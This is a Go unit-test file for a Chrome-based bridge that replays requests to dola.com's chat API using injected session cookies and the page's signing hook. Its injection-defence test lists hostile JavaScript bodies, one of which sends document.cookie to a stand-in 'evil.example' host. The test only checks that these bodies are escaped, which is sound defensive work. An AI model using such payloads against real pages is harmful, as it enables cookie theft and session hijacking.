package main

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func newTestBridge() *bridge {
	return &bridge{
		chromePath: "chrome",
		headless:   true,
		sessions:   map[string]*session{},
		creating:   map[string]chan struct{}{},
	}
}

// newTestSession 造一个不依赖 Chrome 的会话桩(cancel 记录是否被调用)。
func newTestSession(cancelled *bool) *session {
	s := &session{cancel: func() { *cancelled = true }}
	s.lastNano.Store(time.Now().UnixNano())
	return s
}

// --- 路由契约 ---------------------------------------------------------
//
// 这些用例的价值不在覆盖率,而在于钉死后端与桥之间的路径约定:
// 后端 internal/service/dola_bridge.go 的探活打的是 /health。
// 参考实现用的是 /healthz,曾经是一字之差就能让「测试桥」永远失败的坑。

func TestRouteContract(t *testing.T) {
	b := newTestBridge()
	srv := httptest.NewServer(newServeMux(b))
	defer srv.Close()

	cases := []struct {
		name   string
		method string
		path   string
		body   string
	}{
		{name: "健康检查是 /health 而不是 /healthz", method: http.MethodGet, path: "/health"},
		{name: "/healthz 兼容别名仍可用", method: http.MethodGet, path: "/healthz"},
		{name: "执行端点存在", method: http.MethodPost, path: "/execute", body: "bad-json"},
		{name: "释放端点存在", method: http.MethodPost, path: "/release", body: "bad-json"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			req, err := http.NewRequest(tc.method, srv.URL+tc.path, strings.NewReader(tc.body))
			require.NoError(t, err)
			req.Header.Set("content-type", "application/json")
			resp, err := http.DefaultClient.Do(req)
			require.NoError(t, err)
			defer resp.Body.Close()
			// 命中 handler(400/500)即可;未命中会是 404。
			assert.NotEqual(t, http.StatusNotFound, resp.StatusCode,
				"路径 %s 未注册到任何 handler", tc.path)
		})
	}
}

// TestWireContractPinsBackendClientJSON 锁死请求/响应字段名。
// 后端 provider/dola/client.go 的 bridgeRequest / bridgeResponse 用这些 tag 反序列化,
// 任何一侧改字段名都会静默变成"桥返回空 text"→ 上游报 710022002,极难排查。
func TestWireContractPinsBackendClientJSON(t *testing.T) {
	t.Run("请求字段名与后端 bridgeRequest 一致", func(t *testing.T) {
		payload := `{"cookie":"sessionid=abc; sid_guard=def","path":"/chat/completion?aid=495671","body":"{\"prompt\":\"hi\"}","method":"POST"}`
		var req executeReq
		require.NoError(t, json.Unmarshal([]byte(payload), &req))
		assert.Equal(t, "sessionid=abc; sid_guard=def", req.Cookie)
		assert.Equal(t, "/chat/completion?aid=495671", req.Path)
		assert.Equal(t, `{"prompt":"hi"}`, req.Body)
		assert.Equal(t, http.MethodPost, req.Method)
	})

	t.Run("响应字段名与后端 bridgeResponse 一致", func(t *testing.T) {
		// 后端只读 Text 与 Error;这里额外确认 Status/MSToken/AgwLogin 的 tag 没被改坏。
		raw := `{"status":200,"text":"SSE-BODY","msToken":"m1","agwLogin":"1"}`
		var resp executeResp
		require.NoError(t, json.Unmarshal([]byte(raw), &resp))
		assert.Equal(t, 200, resp.Status)
		assert.Equal(t, "SSE-BODY", resp.Text)
		assert.Equal(t, "m1", resp.MSToken)
		assert.Equal(t, "1", resp.AgwLogin)
		assert.Empty(t, resp.Error)
	})

	t.Run("error 字段被后端视为失败信号", func(t *testing.T) {
		// client.go:382 是 `resp.StatusCode != 200 || br.Error != ""` → 失败。
		var resp executeResp
		require.NoError(t, json.Unmarshal([]byte(`{"status":0,"text":"","error":"chrome died"}`), &resp))
		require.NotEmpty(t, resp.Error)
	})
}

// --- 纯函数 -----------------------------------------------------------

func TestCookieKey(t *testing.T) {
	t.Run("同一 cookie 恒定", func(t *testing.T) {
		c := "sessionid=abc; sid_guard=def"
		assert.Equal(t, cookieKey(c), cookieKey(c))
	})
	t.Run("不同 cookie 得到不同 key", func(t *testing.T) {
		assert.NotEqual(t,
			cookieKey("sessionid=abc; sid_guard=def"),
			cookieKey("sessionid=abc; sid_guard=XYZ"),
		)
	})
	t.Run("长度固定为 16 位十六进制(8 字节摘要)", func(t *testing.T) {
		k := cookieKey("whatever")
		assert.Len(t, k, 16)
		assert.Regexp(t, `^[0-9a-f]{16}$`, k)
	})
	t.Run("不泄漏 cookie 原文", func(t *testing.T) {
		secret := "sessionid=SUPERSECRETVALUE; sid_guard=alsosecret"
		assert.NotContains(t, cookieKey(secret), "SUPERSECRET")
	})
}

func TestClipString(t *testing.T) {
	assert.Equal(t, "abc", clipString("abc", 5), "短于上限应原样返回")
	assert.Equal(t, "abcde", clipString("abcde", 5), "恰好等于上限不应截断")
	assert.Equal(t, "abcde", clipString("abcdefgh", 5), "超出上限应截断")
	assert.Equal(t, "", clipString("", 5), "空串不应 panic")
}

func TestBuildFetchExpr(t *testing.T) {
	t.Run("包含 URL/方法/头/体", func(t *testing.T) {
		expr := buildFetchExpr("https://www.dola.com/chat/completion?aid=495671", "POST",
			map[string]string{"content-type": "application/json"}, `{"prompt":"hi"}`)
		assert.Contains(t, expr, "https://www.dola.com/chat/completion?aid=495671")
		assert.Contains(t, expr, `"POST"`)
		assert.Contains(t, expr, "application/json")
		assert.Contains(t, expr, `{\"prompt\":\"hi\"}`)
	})
	t.Run("固定带上凭证模式,否则页面不会带上游需要的 cookie", func(t *testing.T) {
		expr := buildFetchExpr("https://www.dola.com/x", "POST", nil, "")
		assert.Contains(t, expr, `credentials: "include"`)
	})
	t.Run("截断上限与常量一致", func(t *testing.T) {
		expr := buildFetchExpr("https://www.dola.com/x", "POST", nil, "")
		assert.Contains(t, expr, fmt.Sprintf("text.slice(0, %d)", maxResultBytes))
	})
	t.Run("awaitPromise 语义:返回的是 JSON 字符串而非 Promise 壳", func(t *testing.T) {
		expr := buildFetchExpr("https://www.dola.com/x", "POST", nil, "")
		assert.Contains(t, expr, "JSON.stringify")
		assert.Contains(t, expr, "await resp.text()")
	})
	t.Run("body 含引号/换行/JS 片段时仍是合法 JSON 字面量(注入防线)", func(t *testing.T) {
		// 注入防线:body 来自后端(最终来自用户 prompt),必须经 JSON 转义后再嵌进 JS。
		// 一旦这里退化成字符串拼接,就能通过 prompt 在桥进程里执行任意 JS。
		//
		// 断言方式不是"原文是否出现"(转义后原文仍会是子串,那种检查会误报),
		// 而是把生成的 JS 表达式里 body 的位置当作一个 JSON 字符串解回来,
		// 必须与原始 body 逐字节相等 —— 能解码成功本身就证明它没被截断或逃逸。
		hostile := []string{
			`"; alert(1); //`,
			`"}; fetch('https://evil.example/steal?c='+document.cookie); //`,
			"\n}); globalThis.pwned = true; (async () => {",
			"</script><script>alert(1)</script>",
			`{"prompt":"hi","note":"含 \" 引号与 \\ 反斜杠"}`,
			"emoji 🚀 与中文,验证多字节不被截断",
		}
		for _, body := range hostile {
			expr := buildFetchExpr("https://www.dola.com/chat/completion", "POST",
				map[string]string{"content-type": "application/json"}, body)

			got, err := extractJSStringLiteral(t, expr, "body: ")
			require.NoError(t, err, "body 应是可解码的 JSON 字符串字面量: %q", body)
			assert.Equal(t, body, got, "往返解码必须与原始 body 完全一致")
		}
	})

	t.Run("URL/方法/头同样以 JSON 字面量嵌入", func(t *testing.T) {
		expr := buildFetchExpr(`https://www.dola.com/chat/completion?aid=495671&x="1"`, "POST",
			map[string]string{"content-type": "application/json", `X-Odd"Key`: "v"}, `{"a":1}`)

		url, err := extractJSStringLiteral(t, expr, "fetch(")
		require.NoError(t, err)
		assert.Equal(t, `https://www.dola.com/chat/completion?aid=495671&x="1"`, url)

		method, err := extractJSStringLiteral(t, expr, "method: ")
		require.NoError(t, err)
		assert.Equal(t, "POST", method)

		var headers any
		require.NoError(t, extractJSJSONValue(t, expr, "headers: ", &headers))
		parsed, ok := headers.(map[string]any)
		require.True(t, ok, "headers 应解码为 JSON 对象,实际是 %T", headers)
		assert.Equal(t, "application/json", parsed["content-type"])
		assert.Equal(t, "v", parsed[`X-Odd"Key`])
	})
}

// extractJSStringLiteral 从 expr 中定位 marker 之后的那个 JSON 字符串字面量并解码。
// 用来证明「嵌进 JS 的值仍是合法 JSON」,而不是靠脆弱的子串比较。
func extractJSStringLiteral(t *testing.T, expr, marker string) (string, error) {
	t.Helper()
	var out string
	if err := extractJSJSONValue(t, expr, marker, &out); err != nil {
		return "", err
	}
	return out, nil
}

// extractJSJSONValue 把 expr 中 marker 之后的第一个合法 JSON 值解码到 out。
func extractJSJSONValue(t *testing.T, expr, marker string, out any) error {
	t.Helper()
	idx := strings.Index(expr, marker)
	if idx < 0 {
		return fmt.Errorf("表达式里找不到标记 %q", marker)
	}
	rest := strings.TrimLeft(expr[idx+len(marker):], " ")
	return json.NewDecoder(strings.NewReader(rest)).Decode(out)
}

func TestResolveChrome(t *testing.T) {
	t.Run("显式指定且存在时优先采用", func(t *testing.T) {
		dir := t.TempDir()
		p := filepath.Join(dir, "chrome.exe")
		require.NoError(t, os.WriteFile(p, []byte("stub"), 0o600))
		assert.Equal(t, p, resolveChrome(p))
	})
	t.Run("指定路径不存在时不应把不存在的路径原样返回", func(t *testing.T) {
		ghost := filepath.Join(t.TempDir(), "definitely-not-here")
		got := resolveChrome(ghost)
		if got != "" {
			assert.NotEqual(t, ghost, got, "不存在的路径不应被当作可用 Chrome 返回")
			assert.FileExists(t, got)
		}
	})
	t.Run("环境变量可作为第二来源", func(t *testing.T) {
		dir := t.TempDir()
		p := filepath.Join(dir, "chrome-from-env")
		require.NoError(t, os.WriteFile(p, []byte("stub"), 0o600))
		t.Setenv("DOLA_CHROME_PATH", p)
		assert.Equal(t, p, resolveChrome(""))
	})
	t.Run("Windows 候选路径探测不 panic", func(t *testing.T) {
		if runtime.GOOS != "windows" {
			t.Skip("仅在 Windows 生效")
		}
		// 不断言具体结果(取决于机器是否装了 Chrome),只要求不 panic 且返回值可用。
		if got := resolveChrome(""); got != "" {
			assert.FileExists(t, got)
		}
	})
}

// --- handler 行为 -----------------------------------------------------

func TestHandleHealth(t *testing.T) {
	b := newTestBridge()
	srv := httptest.NewServer(newServeMux(b))
	defer srv.Close()

	get := func(t *testing.T, path string) map[string]any {
		t.Helper()
		resp, err := http.Get(srv.URL + path)
		require.NoError(t, err)
		defer resp.Body.Close()
		require.Equal(t, http.StatusOK, resp.StatusCode)
		var out map[string]any
		require.NoError(t, json.NewDecoder(resp.Body).Decode(&out))
		return out
	}

	t.Run("空会话池时 ok 且 sessions 为 0", func(t *testing.T) {
		for _, p := range []string{"/health", "/healthz"} {
			out := get(t, p)
			assert.Equal(t, true, out["ok"], "路径 %s", p)
			assert.Equal(t, true, out["chrome"], "路径 %s", p)
			assert.EqualValues(t, 0, out["sessions"], "路径 %s", p)
		}
	})
	t.Run("会话数被真实统计", func(t *testing.T) {
		cancelled := false
		b.mu.Lock()
		b.sessions[cookieKey("c1")] = newTestSession(&cancelled)
		b.sessions[cookieKey("c2")] = newTestSession(&cancelled)
		b.mu.Unlock()
		defer func() {
			b.mu.Lock()
			b.sessions = map[string]*session{}
			b.mu.Unlock()
		}()
		assert.EqualValues(t, 2, get(t, "/health")["sessions"])
	})
	t.Run("回显 headless", func(t *testing.T) {
		b.headless = false
		assert.Equal(t, false, get(t, "/health")["headless"])
	})
}

func TestHandleRelease(t *testing.T) {
	t.Run("坏 JSON 返回 400", func(t *testing.T) {
		b := newTestBridge()
		rec := httptest.NewRecorder()
		newServeMux(b).ServeHTTP(rec, httptest.NewRequest(http.MethodPost, "/release", strings.NewReader("not-json")))
		assert.Equal(t, http.StatusBadRequest, rec.Code)
		assert.Contains(t, rec.Body.String(), "bad json")
	})

	t.Run("释放存在的会话:调用 cancel 并从池中移除", func(t *testing.T) {
		b := newTestBridge()
		cancelled := false
		key := cookieKey("sessionid=abc; sid_guard=def")
		b.sessions[key] = newTestSession(&cancelled)

		body := fmt.Sprintf(`{"cookie":%q}`, "sessionid=abc; sid_guard=def")
		rec := httptest.NewRecorder()
		newServeMux(b).ServeHTTP(rec, httptest.NewRequest(http.MethodPost, "/release", strings.NewReader(body)))

		assert.Equal(t, http.StatusOK, rec.Code)
		assert.True(t, cancelled, "应调用会话的 cancel")
		assert.NotContains(t, b.sessions, key, "会话应从池中移除")
	})

	t.Run("释放不存在的会话应幂等返回 200", func(t *testing.T) {
		b := newTestBridge()
		rec := httptest.NewRecorder()
		newServeMux(b).ServeHTTP(rec, httptest.NewRequest(http.MethodPost, "/release", strings.NewReader(`{"cookie":"nope"}`)))
		assert.Equal(t, http.StatusOK, rec.Code)
	})
}

func TestHandleExecuteValidation(t *testing.T) {
	cases := []struct {
		name string
		body string
	}{
		{name: "坏 JSON", body: "not-json"},
		{name: "空 body", body: ""},
		{name: "缺 cookie", body: `{"path":"/chat/completion"}`},
		{name: "缺 path", body: `{"cookie":"sessionid=abc"}`},
		{name: "cookie 仅空白", body: `{"cookie":"   ","path":"/chat/completion"}`},
		{name: "path 仅空白", body: `{"cookie":"sessionid=abc","path":"  "}`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			b := newTestBridge()
			rec := httptest.NewRecorder()
			newServeMux(b).ServeHTTP(rec, httptest.NewRequest(http.MethodPost, "/execute", strings.NewReader(tc.body)))
			// 这些都在拉起 Chrome 之前就被拒,不该出现 5xx。
			assert.Equal(t, http.StatusBadRequest, rec.Code, "body=%s", tc.body)
		})
	}
}

func TestDropSessionAndCloseAll(t *testing.T) {
	t.Run("dropSession 只影响目标 cookie", func(t *testing.T) {
		b := newTestBridge()
		var a, c bool
		b.sessions[cookieKey("a")] = newTestSession(&a)
		b.sessions[cookieKey("c")] = newTestSession(&c)

		b.dropSession("a")

		assert.True(t, a, "目标会话应被 cancel")
		assert.False(t, c, "其它会话不应被 cancel")
		assert.NotContains(t, b.sessions, cookieKey("a"))
		assert.Contains(t, b.sessions, cookieKey("c"))
	})

	t.Run("closeAll 清空全部会话(进程退出时用)", func(t *testing.T) {
		b := newTestBridge()
		var a, c bool
		b.sessions[cookieKey("a")] = newTestSession(&a)
		b.sessions[cookieKey("c")] = newTestSession(&c)

		b.closeAll()

		assert.True(t, a)
		assert.True(t, c)
		assert.Empty(t, b.sessions, "退出后不能留下孤儿 Chrome 会话")
	})
}

// --- 未覆盖的边界(显式记录,避免"看起来全覆盖"的错觉) -----------------
//
// 以下路径需要真实 Chrome 才能跑,单测覆盖不到,只能在真机验证:
//   - createSession:拉起 Chrome、注入 cookie、等页面 SDK 就绪
//   - waitSignerReady:轮询 window.bdms 签名钩子
//   - handleExecute 的成功分支:在页面上下文执行 fetch 并回传 SSE 文本
//
// 另外 session()/reapLoop() 的并发路径依赖真实时间与浏览器生命周期,
// 这里只覆盖了它们依赖的纯数据结构操作(池的增删与计数)。
func TestUncoveredRequiresRealChrome(t *testing.T) {
	t.Skip("需要真实 Chrome 与一枚有效 dola 登录 cookie,属于集成验证范围")
}
